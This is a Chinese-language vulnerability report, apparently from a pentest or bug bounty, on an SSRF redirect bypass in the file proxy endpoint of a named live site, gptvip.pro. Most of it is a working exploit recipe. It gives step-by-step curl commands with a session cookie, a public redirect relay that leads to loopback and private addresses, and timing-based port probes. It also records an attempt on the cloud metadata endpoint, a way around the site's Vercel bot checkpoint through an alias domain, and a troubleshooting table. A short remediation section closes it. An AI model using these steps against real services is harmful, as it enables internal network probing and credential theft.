# gptvip.pro /api/proxy/file 首跳白名单 + fetch 默认 follow → SSRF（重定向绕过）

## 结论

`GET /api/proxy/file?url=<urlencoded>` 是真实存在的服务端代理 handler（匿名 401，任意已注册普通用户可用）。
它的服务端请求校验只作用于**首跳 URL**：

1. 必须是 `https:`
2. 拒绝 IP 字面量与单标签主机（`Host not allowed`）
3. 对首跳主机做 DNS 解析，要求全部地址为公网

但最后一步 `fetch(parsed.toString())` **没有设置 `redirect: 'manual'`**，默认 `redirect: 'follow'`，
3xx 的第二跳不再经过任何协议或地址校验。用一个公网 https 的 301 中继即可：
- https → http 协议降级（绕过 "Only https allowed"）
- 第二跳指向 127.0.0.1 / 10.0.0.1 等私网地址（绕过 "Host not allowed" 与 DNS 公网校验）

实测时延差分证明服务端**真的发起了对内网/回环的出站连接**，可用于端口存活/服务指纹探测。
未取回内网响应体（目标容器回环面为空），故 severity=medium。

## 指纹 / 定位

- 路由来自目标自身公开客户端 chunk 引用的 API 面；本地 ShipAny 源码 `src/app/api/proxy/file/route.ts` 与线上响应逐字对应。
- 错误文案族（命中即确认线上实现未分叉）：
  - 匿名无 Cookie：`Unauthorized`（12B，HTTP 401）
  - `Missing url parameter`
  - `Invalid url`
  - `Only https allowed`
  - `Host not allowed`（16B，HTTP 400）
  - `Failed to fetch file: <statusText>`

## 前置条件

- 任意已注册并邮箱验证的普通用户会话（`isAdmin:false` 即可；站点开放自注册）。
- 一个可返回 301/302 的公网 https 中继：自建短链 / 自控域名 302 / `https://httpbingo.org/redirect-to?url=<urlencoded>`。
- **必须直连**：`curl --noproxy '*'`（或 Python `requests(trust_env=False)`）。平台代理对该目标 TLS 不通，走代理会得到 000 假阴性。
- 主域 `/api/*` 若被 Vercel Security Checkpoint 拦截（403 + `x-vercel-mitigated: challenge`），改用同 deployment 的别名域 `static.<主域>`。

## 复现步骤（每步都要留，缺一步判据不成立）

```bash
T=https://static.<主域>          # 别名域，与主站同一 deployment
S='__Secure-better-auth.session_token=<REDACTED>'   # 任一普通用户会话

# 0) 匿名基线：证明 handler 真实存在（非 catch-all 404），第一层是会话校验
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/api/proxy/file"
# 期望 401 12

# 1) 会话基线：证明代理功能正常、普通用户可用
curl -sS -k --noproxy '*' -H "Cookie: $S" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/api/proxy/file?url=https%3A%2F%2Fexample.com%2F"
# 期望 200 577（返回 Example Domain 完整 HTML）

# 2) 首跳校验对照：证明白名单存在，且只校验第一跳
curl -sS -k --noproxy '*' -H "Cookie: $S" "$T/api/proxy/file?url=https%3A%2F%2F127.0.0.1%2F"
# 期望 400 16 "Host not allowed"
curl -sS -k --noproxy '*' -H "Cookie: $S" "$T/api/proxy/file?url=https%3A%2F%2Flocaltest.me%2F"
# 期望 500（localtest.me 解析到 127.0.0.1，被 assertPublicHostname 拦）

# 3) 重定向跟随确认：同一信誉良好的 https 中继，跳到公网目标
curl -sS -k --noproxy '*' -H "Cookie: $S" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/api/proxy/file?url=https%3A%2F%2Fhttpbingo.org%2Fredirect-to%3Furl%3Dhttps%253A%252F%252Fexample.com%252F"
# 期望 200 577（= fetch 使用默认 redirect:'follow'）

# 4) 决定性绕过：https 首跳 → 301 → http://127.0.0.1/（协议降级 + 回环）
curl -sS -k --noproxy '*' -H "Cookie: $S" -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
  "$T/api/proxy/file?url=<urlencoded https 中继，其 Location: http://127.0.0.1/>"
# 实测 500 21 0.433871

# 5) 时延差分（同批对照，证明真实出站而非校验层被拒）
#    Location: http://10.0.0.1/          → 500 21 10.648584
#    Location: http://example.com:81/    → 500 21 10.665295
#    Location: http://127.0.0.1:22/      → 500 21 0.370457
#    Location: http://127.0.0.1:3306/    → 500 21 0.373253
#    Location: http://127.0.0.1:6379/    → 500 21 0.379547
```

## 判据

- 401 / 12B `Unauthorized`：handler 存在，需会话（不是 404 假路由）。
- 200 / 577B + Example Domain：代理功能可用，低权限普通用户即可使用。
- 400 / 16B `Host not allowed`：首跳 IP 字面量被拦 ⇒ 校验点在第一跳。
- `redirect-to` 公网目标回 200：`redirect` 是默认的 `follow`。
- **核心判据**：同一批次内，回环地址组 ~0.37–0.43s（本地栈无监听 → 快速 RST），
  不可路由私网 `10.0.0.1` 与公网关闭端口 `example.com:81` ~10.6s（SYN 重传超时）。
  25 倍时延差分 ⇒ 连接确实到达内核网络栈、真实发起对内网/回环的出站连接。
  若第二跳在校验层被拦，两组时延应当同量级。

## 利用面与边界

- 能力：持任意自注册账号即可把该接口当内网探测器（端口存活 / 服务指纹），并具备读取内网 HTTP 服务响应的能力（同一 handler 会把响应体代理回来，只是本次目标回环面无监听服务）。
- 本次未闭环的部分：未取回任何内网 HTTP 响应体；云元数据 `169.254.169.254` 经中继回 500 / 0.44s 快速拒绝，未取到凭据。因此定 medium 而非 high/critical。
- 目标为无状态函数容器，回环 80/22/3306/6379 均无监听（快速拒绝），但这不削弱「探测能力成立」的结论。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| `000` / TLS 握手失败 | 没加 `--noproxy '*'`，走了平台代理 |
| 401 / 12B | 无 Cookie 或会话过期；需先自注册并邮箱验证 |
| 400 `Invalid url` / `Only https allowed` | 首跳不是合法 https URL，`url=` 参数未完整百分号编码 |
| 400 `Host not allowed` | 首跳用了 IP 字面量或单标签主机（这是预期对照，不是失败） |
| 500 但耗时 ~0.4s | 第二跳连到了回环但无监听（RST），本身就是成功证据 |
| 两组耗时都 ~0.4s 或都 ~10s | 中继未真正 301/302，或环境网络不同，需重取中继并同批对照 |
| 主域 403 + `x-vercel-mitigated: challenge` | 命中 Vercel Security Checkpoint，换 `static.<主域>` 别名域 |

## 修复要点（给防守方）

`fetch(target, { redirect: 'manual' })`，并在跟随每一跳前重新执行协议/主机/DNS 校验；
或使用只允许固定域名的出站代理白名单。